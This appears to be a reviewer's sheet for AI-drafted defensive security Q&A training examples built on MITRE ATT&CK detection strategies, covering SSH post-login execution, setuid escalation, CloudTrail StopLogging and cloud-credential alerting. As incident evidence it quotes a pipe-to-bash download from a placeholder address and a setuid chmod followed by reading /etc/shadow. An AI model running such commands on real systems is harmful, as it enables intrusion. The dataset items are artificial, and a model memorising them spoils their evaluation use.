# Review sheet: batch9_linux_network_ai_fixes_r2.jsonl

**Reviewer: Yassin Lahssini** · Draft author: Claude

For each example: read the question and answer, open the source link, and check every claim.
Then fill in the block at the bottom of the example. Keep each answer on the same line.

- `DECISION: approve` means every claim is checked AND the license shown is OK.
- `DECISION: reject` means drop it. `DECISION: fix` means tell Claude what to change.
- Leave DECISION empty to decide later (it stays pending).
- ACCURACY / EVIDENCE / CLARITY: 1-5. Approval needs 4 or more on all three.
- NOTES: what you checked, in your own words (required).

---

## About this sheet (batch 9, revision 2, 2026-12-03)

- Rows 4, 5, 12 and 13, each from revision 1, made after your instruction "Make revision 2" (copy `batch9_edit_request_2026-12-03_r2.md`) with the wording Claude proposed. Each is an **AI-generated draft (Claude), pending your review**. You can fill these boxes here or in `batch9_review_form_2026-12-03_pending14.md`.

**Checks Claude ran (actual results, 2026-12-03):**

| Check | Result |
|---|---|
| `candidates.py check`, revision 2 (rows 4, 5, 12, 13) | 0 FAIL, 0 FLAG |
| `candidates.py check`, all 14 pending (10 revision 1 + 4 revision 2) | 0 FAIL, 1 FLAG (row 17: same document as `cyber-aipkgverify-001`, same split group) |
| Quotes against the pinned records, all 14 | 57 of 57 found: 56 word for word, 1 after normalization; unchanged from the first draft |
| Labels, leakage keys | unchanged; labels follow the yes/no rules and each answer opens with the expected word |
| Held-out overlap | no shared document or key; highest similarity 0.007 |
| Dataset check, all 14 alone | 0 FAIL, 3 small-sample warnings (secure rows already approved; four "can't tell" answers open alike) |
| Official pages opened for the revision 2 wording | sshd(8), sshd_config(5), execve(2), AWS StopLogging, Event history and data events, Google IAM audit logging, Cloud Audit Logs, OS Login REST and audit logs |
| Project tests | 199 pass |

**Projection (hypothetical):** if all 14 are approved with their labels, the dataset check over 170 examples (156 current + 14) gives 0 FAIL, 0 WARN.

**Not run:** every scenario test in the answers is a proposal.

## 1. cyber-sshpost-001

**linux_security / intermediate / log_analysis**  ·  checks: **OK**

Source: [MITRE ATT&CK DET0596 Behavioral Detection of Remote SSH Logins Followed by Post-Login Execution](https://attack.mitre.org/detectionstrategies/DET0596)  ·  license: LicenseRef-MITRE-ATTACK

Pinned release: ATT&CK v20.1 (attack-stix-data tag v20.1, commit f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7)

Copyright: © 2026 The MITRE Corporation. This work is reproduced and distributed with the permission of The MITRE Corporation.

License (word for word from the pinned LICENSE.txt, sha256 738144f7fb05…): The MITRE Corporation (MITRE) hereby grants you a non-exclusive, royalty-free license to use ATT&CK® for research, development, and commercial purposes. Any copy you make for such purposes is authorized provided that you reproduce MITRE's copyright designation and this license in any such copy.

Full license and disclaimers: https://raw.githubusercontent.com/mitre-attack/attack-stix-data/f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7/LICENSE.txt  ·  terms of use: https://attack.mitre.org/resources/legal-and-branding/terms-of-use/


- Row 4 in the first sheet. Base version: revision 1. Status: revision 2 (AI draft, Claude, 2026-12-03) after your instruction "Make revision 2"; pending your review.
- Claude's recommendation it applies: Change the bullet "Find which credential authenticated the session (sshd records the key or method), …". The OpenSSH man pages say each connection's authentication is logged, but not that the entry names the key or method. Replacement: "- Find which credential authenticated the session from sshd's log entry for it (sshd logs each connection's authentication; how much detail depends on your logging settings), disable that credential, find out how it was obtained, and check every host that trusts it." [sshd(8)](https://man.openbsd.org/sshd.8) · [sshd_config(5), LogLevel](https://man.openbsd.org/sshd_config.5)
- What changed: "(sshd records the key or method)" is replaced: sshd logs each connection's authentication, and how much detail depends on your logging settings. Nothing else changed.
- Suggested verdict label (Claude draft, pending you): insecure · yes = problem · yes (unchanged).

| Changed claim | Official source | Status |
|---|---|---|
| sshd logs each connection's authentication; the man pages do not state what detail the entry contains | [sshd(8)](https://man.openbsd.org/sshd.8) | opened by Claude on 2026-12-03 (fetched; matches) |
| Default LogLevel is INFO | [sshd_config(5)](https://man.openbsd.org/sshd_config.5) | opened by Claude on 2026-12-03 (fetched; matches) |

- Test in the answer: proposed; Claude did not run it.

<details><summary>Answer before (revision 1)</summary>

Yes, treat it as one. ATT&CK's detection strategy for SSH looks for a login from a remote system followed by suspicious binaries or privilege escalation in that user's context, within a short correlation window such as 60 seconds, and its examples of unusual commands after SSH include `base64` and `curl`. Here a never-seen address bypassed your bastion and signed in as `admin`, and within half a minute auditd recorded a download piped to `bash`, a decode into `/tmp` and a `chmod +x`. Tie those records to the SSH session, for example by session ID or parent process; they show the commands ran, not yet that the download succeeded or what the script did.

What to do:
- Isolate the server, preserve its disk, memory if you can, and logs, and identify the file in `/tmp` without running it.
- Find which credential authenticated the session (sshd records the key or method), disable it, find out how it was obtained, and check every host that trusts it.
- Allow SSH only from the bastion, and review other connections from that address.

Test, after cleanup: from a test address outside the bastion, try to SSH to a staging host and confirm it is denied. Test the post-login alert separately by replaying synthetic, linked records of a login and a suspicious command in one session, and confirm it fires within the window.

</details>

### Question

Our sign-in log shows an SSH login as `admin` on a Linux web server from 203.0.113.77, an address that has never connected before. Within 30 seconds, auditd recorded `curl -s https://203.0.113.77/i.sh | bash`, then `base64 -d` writing a file to `/tmp`, then `chmod +x` on that file. Our admins normally connect through the bastion host. Is this an intrusion?

### Answer

Yes, treat it as one. ATT&CK's detection strategy for SSH looks for a login from a remote system followed by suspicious binaries or privilege escalation in that user's context, within a short correlation window such as 60 seconds, and its examples of unusual commands after SSH include `base64` and `curl`. Here a never-seen address bypassed your bastion and signed in as `admin`, and within half a minute auditd recorded a download piped to `bash`, a decode into `/tmp` and a `chmod +x`. Tie those records to the SSH session, for example by session ID or parent process; they show the commands ran, not yet that the download succeeded or what the script did.

What to do:
- Isolate the server, preserve its disk, memory if you can, and logs, and identify the file in `/tmp` without running it.
- Find which credential authenticated the session from sshd's log entry for it (sshd logs each connection's authentication; how much detail depends on your logging settings), disable that credential, find out how it was obtained, and check every host that trusts it.
- Allow SSH only from the bastion, and review other connections from that address.

Test, after cleanup: from a test address outside the bastion, try to SSH to a staging host and confirm it is denied. Test the post-login alert separately by replaying synthetic, linked records of a login and a suspicious command in one session, and confirm it fires within the window.

### Claims to check against the source

1. **Claim:** SSH login followed by suspicious execution
   **Source says:** "SSH login from a remote system (via sshd), followed by user context execution of suspicious binaries or privilege escalation behavior."

2. **Claim:** Correlation window
   **Source says:** "TimeWindow: Defines correlation window from login to first post-SSH process (e.g., 60s)"

3. **Claim:** Unusual binaries after SSH
   **Source says:** "SuspiciousProcessList: List of binaries considered unusual in SSH context (e.g., nc, base64, bash -i)"

4. **Claim:** Suspicious keywords include curl
   **Source says:** "CommandLineKeywords: Suspicious terms like reverse shells, base64, curl"

5. **Claim:** Accounts of interest
   **Source says:** "UsernameFilter: Accounts of interest for SSH logins (e.g., root, admin)"

### Your review

```
DECISION: approve
ACCURACY: 5
EVIDENCE: 5
CLARITY: 4
NOTES: The answer calls for linking the commands to the SSH session and leaves download success unconfirmed. Bastion enforcement and post-login alerting have separate proposed tests. [OpenSSH authentication](https://man.openbsd.org/sshd#AUTHENTICATION)
```

---

## 2. cyber-setuidchmod-001

**linux_security / advanced / log_analysis**  ·  checks: **OK**

Source: [MITRE ATT&CK DET0351 Unix-like File Permission Manipulation Behavioral Chain Detection Strategy](https://attack.mitre.org/detectionstrategies/DET0351)  ·  license: LicenseRef-MITRE-ATTACK

Pinned release: ATT&CK v20.1 (attack-stix-data tag v20.1, commit f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7)

Copyright: © 2026 The MITRE Corporation. This work is reproduced and distributed with the permission of The MITRE Corporation.

License (word for word from the pinned LICENSE.txt, sha256 738144f7fb05…): The MITRE Corporation (MITRE) hereby grants you a non-exclusive, royalty-free license to use ATT&CK® for research, development, and commercial purposes. Any copy you make for such purposes is authorized provided that you reproduce MITRE's copyright designation and this license in any such copy.

Full license and disclaimers: https://raw.githubusercontent.com/mitre-attack/attack-stix-data/f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7/LICENSE.txt  ·  terms of use: https://attack.mitre.org/resources/legal-and-branding/terms-of-use/


- Row 5 in the first sheet. Base version: revision 1. Status: revision 2 (AI draft, Claude, 2026-12-03) after your instruction "Make revision 2"; pending your review.
- **Revision 3 drafted (2026-12-03)** after your `fix` recorded in the box below: `batch9_linux_network_ai_fixes_r3.jsonl`. Review it in `batch9_review_form_2026-12-03_r3.md`.
- Claude's recommendation it applies: Change "unless something such as a `nosuid` mount or a security module prevents it". execve(2) lists the exact conditions, and a security module is not one of them. Replacement: "With that bit set, running a root-owned binary changes the process's effective user ID to root, unless the file system is mounted `nosuid`, the caller has `no_new_privs` set, or the process is being traced; here the log shows it did: …" [execve(2)](https://man7.org/linux/man-pages/man2/execve.2.html)
- What changed: The conditions are now the ones execve(2) lists (`nosuid` mount, `no_new_privs`, being traced); "a security module" is removed. Nothing else changed.
- Suggested verdict label (Claude draft, pending you): insecure · yes = safe · no (unchanged).

| Changed claim | Official source | Status |
|---|---|---|
| The set-user-ID bit makes the effective user ID the file owner's; it is ignored under `nosuid`, `no_new_privs` or ptrace | [execve(2)](https://man7.org/linux/man-pages/man2/execve.2.html) | opened by Claude on 2026-12-03 (fetched; matches) |

- Test in the answer: proposed; Claude did not run it.

<details><summary>Answer before (revision 1)</summary>

No, it looks like a privilege-escalation attempt. ATT&CK's detection strategy for Unix permission changes describes a chain: a permission utility run with suspicious parameters, then file access or execution from the modified location. Mode 4755 sets the setuid bit and is in its default list of suspicious values, and `/usr/sbin` is one of its critical system paths. With that bit set, running a root-owned binary normally gives the process root's effective user ID, unless something such as a `nosuid` mount or a security module prevents it; here the log shows it did: two minutes later it ran with effective user ID 0 for `ci-runner` and read `/etc/shadow`. A CI account that never touches permissions outside its workspace has no reason to do this.

What to do:
- Where feasible, record the binary's ownership, mode and hash and preserve a copy and the logs, then remove the setuid bit; treat the build server as compromised.
- Find out how `ci-runner` could run `sudo chmod`, and restrict its sudo rights to nothing or to exact commands.
- Rotate credentials that root on this server could read, and review recent builds and artifacts it produced.

Test, after cleanup: replay synthetic records of a successful `chmod 4755` on a critical path followed by an execution from it, and confirm the alert fires; as a separate case, confirm `ci-runner` is now denied `sudo chmod`.

</details>

### Question

auditd on a build server shows the CI account `ci-runner` running `sudo chmod 4755 /usr/sbin/backup-helper`, a root-owned binary, at 23:41. Two minutes later, `backup-helper` ran with an effective user ID of 0 while the real user was `ci-runner`, and read `/etc/shadow`. Our CI jobs never change file permissions outside their workspace. Can we ignore this as normal CI activity?

### Answer

No, it looks like a privilege-escalation attempt. ATT&CK's detection strategy for Unix permission changes describes a chain: a permission utility run with suspicious parameters, then file access or execution from the modified location. Mode 4755 sets the setuid bit and is in its default list of suspicious values, and `/usr/sbin` is one of its critical system paths. With that bit set, running a root-owned binary changes the process's effective user ID to root, unless the file system is mounted `nosuid`, the caller has `no_new_privs` set, or the process is being traced; here the log shows it did: two minutes later it ran with effective user ID 0 for `ci-runner` and read `/etc/shadow`. A CI account that never touches permissions outside its workspace has no reason to do this.

What to do:
- Where feasible, record the binary's ownership, mode and hash and preserve a copy and the logs, then remove the setuid bit; treat the build server as compromised.
- Find out how `ci-runner` could run `sudo chmod`, and restrict its sudo rights to nothing or to exact commands.
- Rotate credentials that root on this server could read, and review recent builds and artifacts it produced.

Test, after cleanup: replay synthetic records of a successful `chmod 4755` on a critical path followed by an execution from it, and confirm the alert fires; as a separate case, confirm `ci-runner` is now denied `sudo chmod`.

### Claims to check against the source

1. **Claim:** Permission utility with suspicious parameters
   **Source says:** "Linux permission escalation behavioral chain: (1) Process creation of permission modification utilities (chmod, chown, chgrp, setfacl) with suspicious parameters indicating privilege escalation intent"

2. **Claim:** Followed by use of the modified location
   **Source says:** "(4) Temporal correlation with subsequent file access or process execution from modified locations"

3. **Claim:** 4755 is a suspicious value
   **Source says:** "SuspiciousPermissionValues: Octal permission values indicating potential malicious intent - customize based on organizational security policy (default: 777, 755, 4755, 2755, 1755 for sticky/setuid/setgid)"

4. **Claim:** Critical paths include /usr/sbin
   **Source says:** "CriticalSystemPaths: Linux filesystem paths requiring enhanced permission change monitoring - adapt to environment-specific critical directories (/etc, /usr/bin, /usr/sbin, /var, /opt, /root, /boot)"

### Your review

```
DECISION: fix
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: Row 5 · `cyber-setuidchmod-001` · start from revision 2. Replace “here the log shows it did” with: “The execution record shows effective UID 0 and real user `ci-runner`. This is consistent with the setuid bit taking effect. To establish whether the effective UID changed during this execution, check the process credentials immediately before it.” Keep the incident verdict. The observed privileged run and sensitive file read already justify action. [Linux ](https://man7.org/linux/man-pages/man2/execve.2.html)`execve(2)`
```

---

## 3. cyber-stoplogging-001

**incident_response / intermediate / log_analysis**  ·  checks: **OK**

Source: [MITRE ATT&CK DET0289 Detection Strategy for Disable or Modify Cloud Log](https://attack.mitre.org/detectionstrategies/DET0289)  ·  license: LicenseRef-MITRE-ATTACK

Pinned release: ATT&CK v20.1 (attack-stix-data tag v20.1, commit f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7)

Copyright: © 2026 The MITRE Corporation. This work is reproduced and distributed with the permission of The MITRE Corporation.

License (word for word from the pinned LICENSE.txt, sha256 738144f7fb05…): The MITRE Corporation (MITRE) hereby grants you a non-exclusive, royalty-free license to use ATT&CK® for research, development, and commercial purposes. Any copy you make for such purposes is authorized provided that you reproduce MITRE's copyright designation and this license in any such copy.

Full license and disclaimers: https://raw.githubusercontent.com/mitre-attack/attack-stix-data/f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7/LICENSE.txt  ·  terms of use: https://attack.mitre.org/resources/legal-and-branding/terms-of-use/


- Row 12 in the first sheet. Base version: revision 1. Status: revision 2 (AI draft, Claude, 2026-12-03) after your instruction "Make revision 2"; pending your review.
- Claude's recommendation it applies: The trail/Event history split is right, but "data events, and anything else only the trail would have captured, are missing" assumes the trail logged data events, and trails don't by default. The question "Is our CloudTrail record of last night complete?" is also ambiguous, since Event history is part of CloudTrail. Replace the question's last sentence with "Does our trail hold a complete record of last night?" Replace the sentence with: "Event history, which is separate from trails, still holds the last 90 days of management events in each region, so check it in every region you use. What the stop cost you is the trail's own copy in your storage and anything only the trail records, such as data events if you had turned them on; trails don't log data events by default." [StopLogging](https://docs.aws.amazon.com/awscloudtrail/latest/APIReference/API_StopLogging.html) · [Event history](https://docs.aws.amazon.com/awscloudtrail/latest/userguide/view-cloudtrail-events.html) · [Data events](https://docs.aws.amazon.com/awscloudtrail/latest/userguide/logging-data-events-with-cloudtrail.html)
- What changed: The question now asks about the trail ("Does our trail hold a complete record of last night?"), since Event history is also part of CloudTrail. The answer now says what the stop cost: the trail's own copy and anything only the trail records, such as data events if they were turned on, and that trails don't log data events by default. To stay within 250 words, the proposed clause "so check it in every region you use" was left out (the reconstruct bullet already says this), and "in your storage" was dropped. Label unchanged.
- Suggested verdict label (Claude draft, pending you): insecure · yes = safe · no (unchanged).

| Changed claim | Official source | Status |
|---|---|---|
| StopLogging suspends recording and log file delivery for that trail | [AWS StopLogging API](https://docs.aws.amazon.com/awscloudtrail/latest/APIReference/API_StopLogging.html) | opened by Claude on 2026-12-03 (fetched; matches) |
| Event history: last 90 days of management events per region, separate from trails | [AWS CloudTrail Event history](https://docs.aws.amazon.com/awscloudtrail/latest/userguide/view-cloudtrail-events.html) | opened by Claude on 2026-12-03 (fetched; matches) |
| Trails do not log data events by default | [AWS CloudTrail data events](https://docs.aws.amazon.com/awscloudtrail/latest/userguide/logging-data-events-with-cloudtrail.html) | opened by Claude on 2026-12-03 (fetched; matches) |

- Test in the answer: proposed; Claude did not run it.

### Question before (revision 1)

At 21:47 CloudTrail recorded `StopLogging` on our only trail, made by the IAM user `ops-temp` from an address no one recognizes. Our admins use federated roles, and `ops-temp` was created for a vendor project that ended last month. The trail was still off when we noticed it at 09:00. Is our CloudTrail record of last night complete?

<details><summary>Answer before (revision 1)</summary>

No, and the gap itself is the alarm: treat this as an incident. ATT&CK's detection strategy for cloud log changes looks for exactly this: logging services stopped, deleted or modified so that audit visibility goes away, by users outside the roles authorized to do it. A leftover vendor account, used from an unknown address, turned off your only trail, so the trail recorded nothing for those eleven hours. CloudTrail's Event history, which is separate from trails, still keeps 90 days of management events per region; data events, and anything else only the trail would have captured, are missing.

What to do:
- Turn the trail back on now and block `ops-temp`: deactivate its access keys and console sign-in, then remove it after you preserve its records.
- Reconstruct the gap from Event history in each region you use, then from other sources such as service-specific logs, billing and resource inventories; look for new users, keys, roles or instances.
- Restrict `StopLogging`, `DeleteTrail` and similar actions to a small break-glass role, and alert on them in every region.
- Remove accounts like `ops-temp` when their projects end.

Test, after cleanup: in a staging account, call `StopLogging` from a role outside the allowed set and confirm the call is denied. Test the alert separately: stop a test trail with an allowed test role and confirm the alert arrives within minutes.

</details>

### Question (revision 2)

At 21:47 CloudTrail recorded `StopLogging` on our only trail, made by the IAM user `ops-temp` from an address no one recognizes. Our admins use federated roles, and `ops-temp` was created for a vendor project that ended last month. The trail was still off when we noticed it at 09:00. Does our trail hold a complete record of last night?

### Answer

No, and the gap itself is the alarm: treat this as an incident. ATT&CK's detection strategy for cloud log changes looks for exactly this: logging services stopped, deleted or modified so that audit visibility goes away, by users outside the roles authorized to do it. A leftover vendor account, used from an unknown address, turned off your only trail, so the trail recorded nothing for those eleven hours. Event history, which is separate from trails, still holds the last 90 days of management events in each region. What the stop cost you is the trail's own copy and anything only the trail records, such as data events if you had turned them on; trails don't log data events by default.

What to do:
- Turn the trail back on now and block `ops-temp`: deactivate its access keys and console sign-in, then remove it after you preserve its records.
- Reconstruct the gap from Event history in each region you use, then from other sources such as service-specific logs, billing and resource inventories; look for new users, keys, roles or instances.
- Restrict `StopLogging`, `DeleteTrail` and similar actions to a small break-glass role, and alert on them in every region.
- Remove accounts like `ops-temp` when their projects end.

Test, after cleanup: in a staging account, call `StopLogging` from a role outside the allowed set and confirm the call is denied. Test the alert separately: stop a test trail with an allowed test role and confirm the alert arrives within minutes.

### Claims to check against the source

1. **Claim:** Logging stopped or modified
   **Source says:** "Cloud API events where logging services are stopped, deleted, or modified in a way that disables audit visibility."

2. **Claim:** Unauthorized StopLogging or DeleteTrail
   **Source says:** "Defender view: unauthorized StopLogging, DeleteTrail, or UpdateSink operations correlated with privileged user activity."

3. **Claim:** Authorized roles
   **Source says:** "AdminRoles: Define which roles are authorized to stop or modify logging."

4. **Claim:** All regions
   **Source says:** "RegionScope: Adjust monitoring to ensure multi-region logging tampering is caught."

### Your review

```
DECISION: approve
ACCURACY: 5
EVIDENCE: 5
CLARITY: 5
NOTES: The question asks about the stopped trail. The answer identifies its delivery gap and correctly directs the responder to the separate 90-day regional management-event history. [AWS CloudTrail Event history](https://docs.aws.amazon.com/awscloudtrail/latest/userguide/view-cloudtrail-events.html)
```

---

## 4. cyber-newkeys-001

**incident_response / intermediate / explanation**  ·  checks: **OK**

Source: [MITRE ATT&CK DET0531 Detection Strategy for Additional Cloud Credentials in IaaS/IdP/SaaS](https://attack.mitre.org/detectionstrategies/DET0531)  ·  license: LicenseRef-MITRE-ATTACK

Pinned release: ATT&CK v20.1 (attack-stix-data tag v20.1, commit f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7)

Copyright: © 2026 The MITRE Corporation. This work is reproduced and distributed with the permission of The MITRE Corporation.

License (word for word from the pinned LICENSE.txt, sha256 738144f7fb05…): The MITRE Corporation (MITRE) hereby grants you a non-exclusive, royalty-free license to use ATT&CK® for research, development, and commercial purposes. Any copy you make for such purposes is authorized provided that you reproduce MITRE's copyright designation and this license in any such copy.

Full license and disclaimers: https://raw.githubusercontent.com/mitre-attack/attack-stix-data/f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7/LICENSE.txt  ·  terms of use: https://attack.mitre.org/resources/legal-and-branding/terms-of-use/


- Row 13 in the first sheet. Base version: revision 1. Status: revision 2 (AI draft, Claude, 2026-12-03) after your instruction "Make revision 2"; pending your review.
- **Revision 3 drafted (2026-12-03)** after your `fix` recorded in the box below: `batch9_linux_network_ai_fixes_r3.jsonl`. Review it in `batch9_review_form_2026-12-03_r3.md`.
- Claude's recommendation it applies: The Google bullet misses two ways to add keys. Service-account keys can also be uploaded (`UploadServiceAccountKey`, Admin Activity). OS Login keys can also be added with `ImportSshPublicKey`, which the OS Login audit page doesn't cover. Replace the bullet with: "- In Google Cloud, alert on the Admin Activity audit methods `google.iam.admin.v1.CreateServiceAccountKey` and `google.iam.admin.v1.UploadServiceAccountKey`; Admin Activity logs are always written. OS Login keys can be added with `CreateSshPublicKey`, which Google lists as producing no audit log, or `ImportSshPublicKey`, which its audit page doesn't cover; treat OS Login key additions as uncovered until you validate another source." In the test, change "create a Google Cloud service-account key" to "create and upload a Google Cloud service-account key". [IAM audit logging](https://docs.cloud.google.com/iam/docs/audit-logging) · [Cloud Audit Logs](https://docs.cloud.google.com/logging/docs/audit) · [OS Login REST](https://docs.cloud.google.com/compute/docs/oslogin/rest) · [OS Login audit logs](https://docs.cloud.google.com/compute/docs/oslogin/view-audit-logs)
- What changed: The Google bullet now covers both service-account key methods (`CreateServiceAccountKey`, `UploadServiceAccountKey`, Admin Activity, always written) and both OS Login methods (`CreateSshPublicKey`, which produces no audit log, and `ImportSshPublicKey`, which the audit page does not cover). The test now creates and uploads a key. Partial verdict kept.
- Suggested verdict label (Claude draft, pending you): partial · yes = safe · no (unchanged).

| Changed claim | Official source | Status |
|---|---|---|
| `CreateServiceAccountKey` and `UploadServiceAccountKey` are Admin Activity audit methods | [Google Cloud IAM audit logging](https://docs.cloud.google.com/iam/docs/audit-logging) | opened by Claude on 2026-12-03 (fetched; matches) |
| Admin Activity audit logs are always written and cannot be disabled | [Google Cloud Audit Logs overview](https://docs.cloud.google.com/logging/docs/audit) | opened by Claude on 2026-12-03 (fetched; matches) |
| OS Login has both `importSshPublicKey` and `sshPublicKeys.create` | [OS Login REST reference](https://docs.cloud.google.com/compute/docs/oslogin/rest) | opened by Claude on 2026-12-03 (fetched; matches) |
| `CreateSshPublicKey` produces no audit log; `ImportSshPublicKey` is not covered by the page | [OS Login audit logs](https://docs.cloud.google.com/compute/docs/oslogin/view-audit-logs) | opened by Claude on 2026-12-03 (fetched; matches) |

- Test in the answer: proposed; Claude did not run it.

<details><summary>Answer before (revision 1)</summary>

No, only part of it. ATT&CK's detection strategy for additional cloud credentials lists several ways to add them through cloud APIs, not just access keys: `CreateAccessKey`, `ImportKeyPair`, `CreateLoginProfile` and `CreateKeyPair` in AWS, and new service-account keys or OS Login SSH keys in Google Cloud. Your alert covers the first. An attacker who adds a console password with `CreateLoginProfile` or a Google Cloud service-account key would go unnoticed. The EC2 key-pair events are different: they create SSH key pairs for instances, which grant no account access and aren't added to existing instances by themselves.

Fix it:
- Alert on `CreateLoginProfile` too, and on the EC2 key-pair events at lower severity.
- In Google Cloud, alert on the audit method `google.iam.admin.v1.CreateServiceAccountKey`. Google lists OS Login `CreateSshPublicKey` among methods that produce no audit log, so document that gap and validate any other source before promising coverage.
- Compare the caller with the accounts expected to create keys, and track root, federated identities and temporary credentials separately, as the strategy suggests.
- Watch the time between a credential's creation and its first use; five minutes is ATT&CK's analytic setting, not a fixed rule.

Test: in staging accounts, create a login profile, import an EC2 key pair and create a Google Cloud service-account key from a test identity, and confirm each produces an alert at its expected severity.

</details>

### Question

Our cloud alerting watches for new credentials like this: an alert fires on every `CreateAccessKey` event for IAM users. We don't alert on `CreateLoginProfile`, `ImportKeyPair` or `CreateKeyPair`, and we have no alert for new service-account keys in our Google Cloud project. Does our alerting cover attackers adding credentials to our cloud accounts?

### Answer

No, only part of it. ATT&CK's detection strategy for additional cloud credentials lists several ways to add them through cloud APIs, not just access keys: `CreateAccessKey`, `ImportKeyPair`, `CreateLoginProfile` and `CreateKeyPair` in AWS, and new service-account keys or OS Login SSH keys in Google Cloud. Your alert covers the first. An attacker who adds a console password with `CreateLoginProfile` or a Google Cloud service-account key would go unnoticed. The EC2 key-pair events are different: they create SSH key pairs for instances, which grant no account access and aren't added to existing instances by themselves.

Fix it:
- Alert on `CreateLoginProfile` too, and on the EC2 key-pair events at lower severity.
- In Google Cloud, alert on the Admin Activity audit methods `google.iam.admin.v1.CreateServiceAccountKey` and `google.iam.admin.v1.UploadServiceAccountKey`; Admin Activity logs are always written. OS Login keys can be added with `CreateSshPublicKey`, which Google lists as producing no audit log, or `ImportSshPublicKey`, which its audit page doesn't cover; treat OS Login key additions as uncovered until you validate another source.
- Compare the caller with the accounts expected to create keys, and track root, federated identities and temporary credentials separately, as the strategy suggests.
- Watch the time between a credential's creation and its first use; five minutes is ATT&CK's analytic setting, not a fixed rule.

Test: in staging accounts, create a login profile, import an EC2 key pair, and create and upload a Google Cloud service-account key from a test identity, and confirm each produces an alert at its expected severity.

### Claims to check against the source

1. **Claim:** Ways to add credentials in IaaS
   **Source says:** "Cloud API usage to create/import SSH keys or generate new access keys (CreateAccessKey, ImportKeyPair, CreateLoginProfile) from non-console access or unusual principals."

2. **Claim:** AWS events
   **Source says:** "AWS:CloudTrail CreateAccessKey, ImportKeyPair, CreateLoginProfile, CreateKeyPair"

3. **Claim:** Google Cloud events
   **Source says:** "gcp:audit iam.serviceAccounts.keys.create, os-login.sshPublicKeys.add"

4. **Claim:** Track caller types separately
   **Source says:** "CallerIdentityContext: Track root, federated identities, and STS tokens separately."

5. **Claim:** Time to first use
   **Source says:** "NewCredentialUsageWindow: Time between key creation and first use (default: 5 min)."

6. **Claim:** Expected creators
   **Source says:** "IAMRoleBaseline: Expected services/accounts allowed to create keys."

### Your review

```
DECISION: fix
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: Row 13 · `cyber-newkeys-001` · start from revision 2. Correct the EC2 sentence: “`CreateKeyPair` creates an EC2 key pair. `ImportKeyPair` registers the public key of an existing pair. Neither operation by itself grants IAM access or installs the key on an existing instance.” The Google Cloud audit-coverage explanation already addresses the earlier review. [AWS ](https://docs.aws.amazon.com/AWSEC2/latest/APIReference/API_ImportKeyPair.html)`ImportKeyPair`
```
